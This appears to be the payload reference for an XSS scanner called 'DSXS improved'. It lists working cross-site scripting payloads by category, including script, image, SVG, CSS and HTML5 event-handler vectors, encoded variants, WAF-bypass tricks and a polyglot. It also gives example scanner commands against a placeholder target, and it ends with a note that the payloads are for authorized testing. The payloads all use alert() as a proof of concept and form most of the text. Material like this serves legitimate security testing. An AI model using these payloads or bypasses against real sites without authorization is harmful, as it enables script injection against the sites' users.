# XSS 페이로드 문서

## 개요

이 문서는 개선된 DSXS 스캐너에서 사용 가능한 모든 XSS 페이로드에 대한 상세 정보를 카테고리별로 정리하여 제공합니다.

## 페이로드 카테고리

### 1. 기본 페이로드 (`basic`)

특별한 인코딩 없이 대부분의 컨텍스트에서 작동하는 기본 XSS 페이로드입니다.

#### Script Tag Payloads
```html
<script>alert('XSS')</script>
<script>alert("XSS")</script>
<script>alert(`XSS`)</script>
```

#### Image Tag Payloads
```html
<img src=x onerror=alert('XSS')>
<img src="x" onerror="alert('XSS')">
<img src='x' onerror='alert("XSS")'>
```

#### SVG Payloads
```html
<svg onload=alert('XSS')>
<svg><script>alert('XSS')</script></svg>
```

#### JavaScript Protocol
```html
javascript:alert('XSS')
```

#### Iframe Payloads
```html
<iframe src=javascript:alert('XSS')>
<iframe src="javascript:alert('XSS')">
```

### 2. Encoded Payloads (`encoded`)

Payloads that use various encoding techniques to bypass filters.

#### HTML Encoded
```html
&lt;script&gt;alert('XSS')&lt;/script&gt;
&lt;img src=x onerror=alert('XSS')&gt;
&lt;svg onload=alert('XSS')&gt;
```

#### URL Encoded
```html
%3Cscript%3Ealert('XSS')%3C/script%3E
%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E
%3Csvg%20onload%3Dalert('XSS')%3E
```

#### Hex Encoded
```html
\x3Cscript\x3Ealert('XSS')\x3C/script\x3E
\x3Cimg\x20src\x3Dx\x20onerror\x3Dalert('XSS')\x3E
```

#### Unicode Encoded
```html
\u003Cscript\u003Ealert('XSS')\u003C/script\u003E
\u003Cimg\u0020src\u003Dx\u0020onerror\u003Dalert('XSS')\u003E
```

#### Base64 Encoded
```html
PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=
PGltZyBzcmM9eCBvbmVycm9yPWFsZXJ0KCdYWFMnKT4=
```

### 3. Event Handler Payloads (`event_handlers`)

Payloads that use various HTML event handlers.

#### Image Events
```html
<img src=x onerror=alert('XSS')>
<img src="x" onerror="alert('XSS')">
<img src='x' onerror='alert("XSS")'>
```

#### Body Events
```html
<body onload=alert('XSS')>
<body onload="alert('XSS')">
<body onload='alert("XSS")'>
```

#### Input Events
```html
<input onfocus=alert('XSS') autofocus>
<input onfocus="alert('XSS')" autofocus>
<input onfocus='alert("XSS")' autofocus>
```

#### Form Events
```html
<select onfocus=alert('XSS') autofocus>
<textarea onfocus=alert('XSS') autofocus>
<keygen onfocus=alert('XSS') autofocus>
```

#### Media Events
```html
<video onloadstart=alert('XSS')>
<audio onloadstart=alert('XSS')>
```

#### HTML5 Events
```html
<details open ontoggle=alert('XSS')>
<summary onclick=alert('XSS')>
```

### 4. SVG Payloads (`svg`)

SVG-based XSS payloads that can bypass many filters.

#### Basic SVG
```html
<svg onload=alert('XSS')>
<svg><script>alert('XSS')</script></svg>
```

#### SVG with Foreign Object
```html
<svg><foreignObject><script>alert('XSS')</script></foreignObject></svg>
```

#### SVG Animation Events
```html
<svg><animate onbegin=alert('XSS')>
<svg><set onbegin=alert('XSS')>
```

### 5. CSS Payloads (`css`)

CSS-based XSS payloads.

#### CSS Import
```html
<style>@import'javascript:alert("XSS")';</style>
```

#### Link Stylesheet
```html
<link rel=stylesheet href=javascript:alert('XSS')>
```

#### CSS Background
```html
<style>body{background:url('javascript:alert("XSS")')}</style>
```

### 6. JavaScript Payloads (`javascript`)

Advanced JavaScript-based XSS payloads.

#### String.fromCharCode
```html
<script>eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))</script>
```

#### Function Constructor
```html
<script>Function('alert("XSS")')()</script>
<script>new Function('alert("XSS")')()</script>
```

#### setTimeout/setInterval
```html
<script>setTimeout('alert("XSS")',0)</script>
<script>setInterval('alert("XSS")',0)</script>
```

### 7. HTML5 Payloads (`html5`)

Modern HTML5 tag-based XSS payloads.

#### Video/Audio Source
```html
<video><source onerror=alert('XSS')>
<audio><source onerror=alert('XSS')>
```

#### Form Actions
```html
<form><button formaction=javascript:alert('XSS')>
```

#### Input Events
```html
<input oninput=alert('XSS')>
```

### 8. WAF Bypass Payloads (`waf_bypass`)

Payloads designed to bypass Web Application Firewalls.

#### Case Variation
```html
<ScRiPt>alert('XSS')</ScRiPt>
<IMG SRC=X ONERROR=ALERT('XSS')>
```

#### String Manipulation
```html
<script>alert(String.fromCharCode(88,83,83))</script>
<script>alert(/XSS/.source)</script>
<script>alert('XSS'.replace(/X/g,'X'))</script>
<script>alert('XSS'.split('').join(''))</script>
<script>alert('XSS'.substr(0,3))</script>
<script>alert('XSS'.slice(0,3))</script>
<script>alert('XSS'.charAt(0)+'XSS'.charAt(1)+'XSS'.charAt(2))</script>
```

### 9. Polyglot Payloads (`polyglot`)

Complex payloads that work in multiple contexts.

#### JavaScript Polyglot
```html
javascript:/*-/*`/*\`/*'/*\"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>
```

## Payload Selection Strategy

### For Basic Testing
Start with `basic` and `encoded` categories:
```bash
python3 dsxs_improved.py -u "http://target.com" --categories "basic,encoded"
```

### For Comprehensive Testing
Use all categories:
```bash
python3 dsxs_improved.py -u "http://target.com" --categories "basic,encoded,event_handlers,svg,css,javascript,html5,waf_bypass,polyglot"
```

### For WAF Bypass Testing
Focus on bypass techniques:
```bash
python3 dsxs_improved.py -u "http://target.com" --categories "waf_bypass,polyglot"
```

## Context-Specific Payloads

### HTML Context
- Basic script tags
- Event handlers
- SVG payloads

### JavaScript Context
- String manipulation
- Function constructors
- Encoded payloads

### CSS Context
- CSS import
- Background URLs
- Link stylesheets

### Attribute Context
- Event handlers in attributes
- JavaScript protocols
- Encoded attributes

## Best Practices

1. **Start Simple**: Begin with basic payloads
2. **Progressive Testing**: Move to more complex payloads
3. **Context Awareness**: Use appropriate payloads for each context
4. **Encoding Variations**: Try different encoding methods
5. **WAF Testing**: Test bypass techniques on protected applications

## Security Considerations

⚠️ **Important**: These payloads are for authorized testing only. Always ensure you have permission before testing any web application.

- Only test on applications you own or have explicit permission to test
- Use in controlled environments for learning purposes
- Be aware of local laws and regulations regarding security testing
